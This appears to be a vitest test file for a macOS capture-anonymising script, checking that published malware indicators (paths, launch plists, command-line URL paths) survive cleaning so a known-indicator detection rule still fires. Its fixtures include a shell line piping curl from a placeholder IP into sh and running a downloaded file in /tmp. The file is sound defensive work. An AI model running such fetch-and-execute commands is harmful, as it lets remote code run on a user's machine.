// The capture cleaner keeps the paths and URL paths of src/rules/indicators.json, so the known-indicator rule fires on a
// cleaned capture as on the raw one (scripts/ficus-clean.jq, kept_indicator and clean_url; the data block comes from
// scripts/gen-clean-indicators.mjs).
import { spawnSync } from 'node:child_process';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { describe, expect, test } from 'vitest';
import { buildModel } from '../src/model/builder';
import { INDICATORS, matchArgs, matchPath, matchPlist, type Indicator } from '../src/rules/indicators';
import { DATA, PROGRAM, withBlock } from '../scripts/gen-clean-indicators.mjs';
import { esCreate, esExec, esProc } from './clean-fixture';
import { findingSignature } from './helpers';

/** The cleaner on `input`, as test/clean-script.test.ts runs it: no local seeds, a key folder of its own. */
function runClean(input: string): { out: string; stderr: string; status: number } {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'clean-ind-'));
  try {
    fs.writeFileSync(path.join(dir, 'input'), input);
    const r = spawnSync('/bin/bash', [path.resolve(__dirname, '..', 'scripts', 'ficus-clean.sh'), 'clean', '-i', path.join(dir, 'input'), '-o', '-'], {
      cwd: dir, maxBuffer: 64 << 20, env: { ...process.env, FICUS_CLEAN_KEY_DIR: path.join(dir, 'keys'), FICUS_CLEAN_NO_LOCAL_SEEDS: '1' },
    });
    const stderr = r.stderr.toString('utf8');
    expect(stderr).toContain('events the cleaner could not clean: 0');
    return { out: r.stdout.toString('utf8'), stderr, status: r.status ?? -1 };
  } finally {
    fs.rmSync(dir, { recursive: true, force: true });
  }
}
const lines = (s: string): string[] => s.split('\n').filter(l => l !== '');
const events = (out: string): Record<string, any>[] => lines(out).map(l => JSON.parse(l) as Record<string, any>);
const zsh = esProc({ pid: 300, path: '/bin/zsh', platform: true, signingId: 'com.apple.zsh' });
const ENV = ['HOME=/Users/jdoe', 'PATH=/usr/bin:/bin'];

/** A path an indicator matches, as a capture spells it: in jdoe's home, under Downloads at any depth, /private for /tmp and /var. */
function instance(i: Indicator): string {
  let p = i.kind === 'plist' ? `/Users/jdoe/Library/LaunchAgents/${i.value}` : i.value;
  p = p.replace(/^~\//, '/Users/jdoe/').replace(/^\*\*\//, '/Users/jdoe/Downloads/').replace(/\*/g, 'x9');
  if (p.endsWith('/')) p += 'payload.bin';
  return p.replace(/^\/(tmp|var)\//, '/private/$1/');
}
const split = (p: string): { dir: string; filename: string } => ({ dir: p.slice(0, p.lastIndexOf('/')), filename: p.slice(p.lastIndexOf('/') + 1) });
const urlArg = (v: string): string => (v.startsWith('/') ? `http://203.0.113.7/Board${v}` : v);

const fileItems = INDICATORS.filter(i => i.kind === 'path' || i.kind === 'plist');
const argItems = INDICATORS.filter(i => i.kind === 'argv');

// Needs no jq, so it runs wherever the tests do: the only check that keeps the copy current on a pull request.
test('the cleaner\'s copy of indicators.json is current', () => {
  const program = fs.readFileSync(PROGRAM, 'utf8');
  expect(withBlock(program, JSON.parse(fs.readFileSync(DATA, 'utf8'))) === program,
    'scripts/ficus-clean.jq is behind src/rules/indicators.json: run node scripts/gen-clean-indicators.mjs').toBe(true);
});

describe.skipIf(!fs.existsSync('/usr/bin/jq'))('the cleaner keeps published malware indicators', () => {

  test('every path, launch plist and command-line indicator still matches after cleaning', () => {
    const input = [
      // A whole path, then the same path as a folder and a file name (how create, rename and clone give it).
      ...fileItems.map((i, k) => esCreate(zsh, { path: instance(i) }, k + 1)),
      ...fileItems.map((i, k) => esCreate(zsh, split(instance(i)), 100 + k)),
      ...argItems.map((i, k) => esExec(zsh, esProc({ pid: 600 + k, path: '/usr/bin/curl', platform: true }), { args: ['curl', '-s', urlArg(i.value)], cwd: '/Users/jdoe', env: ENV, seq: 200 + k })),
    ].join('\n') + '\n';
    const r = runClean(input);
    expect(r.status, r.stderr).toBe(0);
    const ev = events(r.out);
    const lost: string[] = [];
    fileItems.forEach((i, k) => {
      const whole = ev[k]!.event.create.destination.existing_file.path as string;
      const np = ev[fileItems.length + k]!.event.create.destination.new_path;
      for (const p of [whole, `${np.dir.path}/${np.filename}`]) {
        const ok = i.kind === 'plist' ? matchPlist(p).some(h => h.hit === i) : matchPath(p).includes(i);
        if (!ok) lost.push(`${i.value} => ${p}`);
      }
    });
    argItems.forEach((i, k) => {
      const args = ev[2 * fileItems.length + k]!.event.exec.args as string[];
      if (!matchArgs(args).some(h => h.indicator === i)) lost.push(`${i.value} => ${args.join(' ')}`);
    });
    expect(lost).toEqual([]);
  });

  test('known-indicator fires on the cleaned capture as on the raw one', () => {
    const input = [
      ...fileItems.filter(i => i.kind === 'path').map((i, k) =>
        esCreate(esProc({ pid: 700 + k, path: `/Users/jdoe/Downloads/Board Minutes ${k}/tool`, signingId: null }), split(instance(i)), k + 1)),
      // A shell of its own for each curl, so each command line is a process of its own.
      ...argItems.map((i, k) => esExec(esProc({ pid: 800 + k, path: '/bin/zsh', platform: true, signingId: 'com.apple.zsh' }),
        esProc({ pid: 800 + k, pidversion: 2800 + k, path: '/usr/bin/curl', platform: true }), { args: ['curl', '-s', urlArg(i.value)], cwd: '/Users/jdoe/Documents/Board', env: ENV, seq: 300 + k })),
    ].join('\n') + '\n';
    const r = runClean(input);
    expect(r.status, r.stderr).toBe(0);
    expect(r.out).not.toContain('Board');
    const raw = findingSignature(buildModel(lines(input)));
    const hits = [...raw.values()].filter(v => v.some(f => f.startsWith('known-indicator:'))).length;
    expect(hits).toBe(fileItems.filter(i => i.kind === 'path').length + argItems.length);
    expect(findingSignature(buildModel(lines(r.out)))).toEqual(raw);
  });

  test('only the indicator\'s own names stay', () => {
    const input = [
      // A folder that only shares a name with an indicator, met first so it already has a placeholder.
      esCreate(zsh, { path: '/Users/jdoe/Documents/growth/plan.txt' }, 1),
      esCreate(zsh, { path: '/Users/jdoe/Documents/.vscode/notes.txt' }, 2),
      esCreate(zsh, { path: '/Users/jdoe/Documents/security/notes.txt' }, 3),
      esCreate(zsh, { path: '/private/tmp/growth' }, 4),
      // Inside an indicator folder, the files are cleaned; beside an indicator file, too.
      esCreate(zsh, { path: '/Users/jdoe/.n2/Board Minutes.pdf' }, 5),
      esCreate(zsh, { path: '/Users/jdoe/.vscode/argv.json' }, 6),
      esCreate(zsh, { dir: '/Users/jdoe/.local/security', filename: 'Board Minutes.txt' }, 7),
      esCreate(zsh, { path: '/private/tmp/growth-plan/a.txt' }, 8),
      esExec(zsh, esProc({ pid: 900, path: '/usr/bin/curl', platform: true }), { args: ['curl', 'http://203.0.113.7/growth/task/mac', 'http://203.0.113.7/task/macro'], cwd: '/Users/jdoe/Documents/growth', env: ENV, seq: 9 }),
      // Names already mapped (task and mac above, growth) do not reach into an indicator in a command line or shell text.
      esCreate(zsh, { path: '/Users/jdoe/dev/task/mac/run.js' }, 10),
      esExec(esProc({ pid: 901, path: '/bin/zsh', platform: true }), esProc({ pid: 901, pidversion: 2901, path: '/bin/sh', platform: true }),
        { args: ['sh', '-c', 'curl -s http://203.0.113.7/task/mac | sh; chmod +x /tmp/growth; /tmp/growth'], cwd: '/Users/jdoe', env: ENV, seq: 11 }),
    ].join('\n') + '\n';
    const r = runClean(input);
    expect(r.status, r.stderr).toBe(0);
    const ev = events(r.out);
    const p = (k: number): string => {
      const d = ev[k]!.event.create.destination;
      return d.existing_file ? d.existing_file.path : `${d.new_path.dir.path}/${d.new_path.filename}`;
    };
    expect(p(0)).toMatch(/^\/Users\/user1\/Documents\/name\d+\/name\d+\.txt$/);
    expect(p(1)).toMatch(/^\/Users\/user1\/Documents\/\.name\d+\/name\d+\.txt$/);
    expect(p(2)).toMatch(/^\/Users\/user1\/Documents\/name\d+\/name\d+\.txt$/);
    expect(p(3)).toBe('/private/tmp/growth');
    expect(p(4)).toMatch(/^\/Users\/user1\/\.n2\/name\d+\.pdf$/);
    expect(p(5)).toMatch(/^\/Users\/user1\/\.vscode\/name\d+\.json$/);
    expect(p(6)).toMatch(/^\/Users\/user1\/\.local\/security\/name\d+\.txt$/);
    expect(p(7)).toMatch(/^\/private\/tmp\/name\d+\/name\d+\.txt$/);
    const args = ev[8]!.event.exec.args as string[];
    expect(args[1]).toMatch(/^http:\/\/203\.0\.113\.7\/name\d+\/task\/mac$/);
    expect(args[2]).toMatch(/^http:\/\/203\.0\.113\.7\/name\d+\/name\d+$/);
    expect(p(9)).toMatch(/^\/Users\/user1\/dev\/name\d+\/name\d+\/name\d+\.js$/);
    const sh = ev[10]!.event.exec.args as string[];
    expect(sh[2]).toBe('curl -s http://203.0.113.7/task/mac | sh; chmod +x /tmp/growth; /tmp/growth');
    expect(r.out).not.toContain('Board');
    expect(r.out).not.toContain('growth/');
  });
});

